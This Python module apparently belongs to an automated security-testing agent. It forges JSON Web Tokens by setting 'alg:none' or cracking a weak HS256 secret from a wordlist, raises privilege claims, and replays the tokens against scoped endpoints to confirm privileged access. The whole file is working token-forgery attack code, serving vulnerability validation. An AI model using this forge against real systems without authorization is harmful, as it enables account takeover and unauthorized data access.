"""JWT-forgery battery class: deterministic token forge + differential confirm.

JWT forgery (alg:none, weak HS256 secret) is high-impact but was skill-only with
no deterministic oracle. This module supplies the two missing pieces:

  1. the FORGE -- pure-stdlib, dependency-free: strip the signature / set
     `alg:none` and escalate a privilege claim (`forge_alg_none`), or crack a
     weak HS256 secret and re-sign an escalated token (`crack_hs256` +
     `forge_weak_secret`). The arsenal `jwt_tool` is driven for the crack when a
     `cracker_fn` is injected; an in-process wordlist is the offline fallback.
  2. the CONFIRM -- it does NOT re-implement authorization replay. The forged
     token is routed through `impact_validation.forge_differential`, which proves
     the forge by UNLOCKED PRIVILEGED ACCESS (the forged token reaches a response
     the SAME token un-escalated cannot), never by "token accepted / 200".

Mirrors `battery/authz_leads.py` (surface -> impact_validation) and
`orchestrator._route_authz_leads` (strong verdict -> staged candidate). Pure +
offline + fail-soft; the PoC forges a token and replays a READ only (ROE: no
writes).
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
import re
from pathlib import Path

import yaml

log = logging.getLogger("amaterasu.battery.jwt_forge")

_SPEC_ROOT = Path(__file__).resolve().parent / "jwt"

# A JWT on the wire: header.payload.signature, each base64url. The signature
# segment may be empty (an already-alg:none token).
_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*")


# --- base64url + segment codec (stdlib only) --------------------------------

def _b64url_decode(seg: str) -> bytes:
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _encode_segment(obj) -> str:
    raw = json.dumps(obj, separators=(",", ":"), sort_keys=True).encode("utf-8")
    return _b64url_encode(raw)


def decode_jwt(token: str) -> tuple[dict, dict, str]:
    """(header, payload, signature-segment). Raises ValueError on a non-JWT."""
    parts = str(token or "").split(".")
    if len(parts) != 3:
        raise ValueError("not a three-segment JWT")
    header = json.loads(_b64url_decode(parts[0]))
    payload = json.loads(_b64url_decode(parts[1]))
    if not isinstance(header, dict) or not isinstance(payload, dict):
        raise ValueError("JWT header/payload is not a JSON object")
    return header, payload, parts[2]


# --- the forge --------------------------------------------------------------

def forge_alg_none(token: str, escalate: dict, alg_variants=("none",)) -> list[str]:
    """Return one forged token per `alg` spelling: signature stripped (empty
    third segment), header `alg` set to the spelling, `escalate` merged over the
    claims. Non-escalated claims (e.g. `sub`) are preserved verbatim."""
    header, payload, _ = decode_jwt(token)
    new_payload = {**payload, **(escalate or {})}
    out: list[str] = []
    for alg in (alg_variants or ["none"]):
        hdr = {**header, "alg": alg}
        out.append(f"{_encode_segment(hdr)}.{_encode_segment(new_payload)}.")
    return out


def _hs256_sign(signing_input: str, secret: str) -> str:
    dig = hmac.new(str(secret).encode("utf-8"), signing_input.encode("utf-8"),
                   hashlib.sha256).digest()
    return _b64url_encode(dig)


def crack_hs256(token: str, wordlist, *, cracker_fn=None) -> str | None:
    """Recover the HS256 secret. Drives `cracker_fn` (the arsenal `jwt_tool`
    adapter) first when supplied; falls back to verifying each `wordlist` secret
    against the token's OWN signature. Returns the secret, or None."""
    if cracker_fn is not None:
        try:
            got = cracker_fn(token, list(wordlist or []))
            if got:
                return str(got)
        except Exception:  # noqa: BLE001 - never let a tool error kill the fallback
            log.debug("cracker_fn raised; using wordlist fallback", exc_info=True)
    try:
        hb, pb, sig = str(token).split(".")
    except ValueError:
        return None
    signing_input = f"{hb}.{pb}"
    for secret in (wordlist or []):
        if hmac.compare_digest(_hs256_sign(signing_input, secret), sig):
            return str(secret)
    return None


def forge_weak_secret(token: str, escalate: dict, secret: str) -> str:
    """Re-sign an escalated token under HS256 with `secret`."""
    header, payload, _ = decode_jwt(token)
    hdr = {**header, "alg": "HS256"}
    new_payload = {**payload, **(escalate or {})}
    hb, pb = _encode_segment(hdr), _encode_segment(new_payload)
    return f"{hb}.{pb}.{_hs256_sign(f'{hb}.{pb}', secret)}"


def forge_tokens(token: str, spec: dict, *, cracker_fn=None) -> list[str]:
    """Produce forged tokens for `spec['technique']`. Fail-soft: returns [] when
    the token is not a JWT or the secret cannot be recovered."""
    escalate = spec.get("escalate_claims") or {}
    tech = spec.get("technique")
    try:
        if tech == "alg-none":
            return forge_alg_none(token, escalate, spec.get("alg_variants") or ["none"])
        if tech == "weak-secret-hs256":
            secret = crack_hs256(token, spec.get("secret_wordlist") or [],
                                 cracker_fn=cracker_fn)
            if not secret:
                return []
            return [forge_weak_secret(token, escalate, secret)]
    except Exception:  # noqa: BLE001 - a malformed token is a dead lead, not a crash
        log.debug("forge_tokens failed for technique %s", tech, exc_info=True)
    return []


# --- identity plumbing ------------------------------------------------------

def extract_jwt_from_identity(identity: dict | None) -> str | None:
    """Find a JWT anywhere on an AuthContext identity (header values or cookie
    values). Returns the first three-segment `eyJ...` token, or None."""
    if not isinstance(identity, dict):
        return None
    m = _JWT_RE.search(json.dumps(identity))
    return m.group(0) if m else None


def build_forged_identity(base_identity: dict, original_token: str,
                          forged_token: str) -> dict:
    """A deep copy of `base_identity` with `original_token` swapped for
    `forged_token` wherever it appears (header OR cookie -- transport-agnostic),
    so the forged token lands in the exact slot the real one used. The base
    identity is left untouched."""
    raw = json.dumps(base_identity).replace(original_token, forged_token)
    forged = json.loads(raw)
    forged["name"] = f"{base_identity.get('name') or 'base'}+jwt-forged"
    return forged


# --- spec loading -----------------------------------------------------------

def load_forge_specs(root: Path | None = None) -> list[dict]:
    """Load the JWT forge-spec YAMLs (`agent/battery/jwt/*.yaml`). Fail-soft per
    file; a malformed spec is skipped, never raised."""
    base = Path(root) if root is not None else _SPEC_ROOT
    out: list[dict] = []
    for path in sorted(base.glob("*.yaml")):
        try:
            raw = yaml.safe_load(path.read_text())
            if isinstance(raw, dict) and raw.get("technique") and raw.get("vuln_class"):
                out.append(raw)
            else:
                log.warning("skipping malformed jwt forge spec %s", path)
        except Exception as exc:  # noqa: BLE001 - fail-soft per-file
            log.warning("skipping unreadable jwt forge spec %s: %s", path, exc)
    return out


# --- candidate shaping ------------------------------------------------------

def candidates_from_endpoints(endpoints: list[dict]) -> list[dict]:
    """Shape privileged/authenticated endpoints into forge candidates (same
    dict shape `impact_validation` consumes). Deduped by (url|path, method)."""
    out: list[dict] = []
    seen: set[tuple] = set()
    for ep in endpoints or []:
        target = ep.get("url") or ep.get("seed_url") or ep.get("path")
        if not target:
            continue
        method = str(ep.get("method", "GET")).upper()
        key = (target, method)
        if key in seen:
            continue
        seen.add(key)
        out.append({"vuln_class": "jwt-forgery", "url": target, "seed_url": target,
                    "method": method, "endpoint": ep})
    return out


# --- routing (mirrors orchestrator._route_authz_leads) ----------------------

def route_forge_leads(candidates, specs, *, base_identity, scope_gate, send_fn,
                      cracker_fn=None, confirm_fn=None) -> list[dict]:
    """Forge a token from `base_identity`'s real JWT per each spec, confirm each
    forge through `impact_validation.forge_differential`, and stage ONLY a strong
    differential. No JWT on the base identity -> nothing forged -> []."""
    from amaterasu.agent import impact_validation
    confirm_fn = confirm_fn or impact_validation.forge_differential
    token = extract_jwt_from_identity(base_identity)
    staged: list[dict] = []
    if not token:
        return staged
    for cand in candidates or []:
        confirmed = False
        for spec in specs or []:
            for forged in forge_tokens(token, spec, cracker_fn=cracker_fn):
                forged_identity = build_forged_identity(base_identity, token, forged)
                res = confirm_fn(cand, base_identity=base_identity,
                                 forged_identity=forged_identity,
                                 scope_gate=scope_gate, send_fn=send_fn)
                top = (res or {}).get("top")
                if res and res.get("ran") and top and top.get("confidence") == "strong":
                    staged.append({
                        "vuln_class": "jwt-forgery", "url": cand.get("url"),
                        "source": "battery-jwt-forge",
                        "battery_evidence": {
                            "tier": "strong", "otype": "jwt-forge-authz-diff",
                            "technique": spec.get("technique"),
                            "evidence": top, "url": cand.get("url")}})
                    confirmed = True
                    break
            if confirmed:
                break  # one proven forge per candidate is enough
    return staged
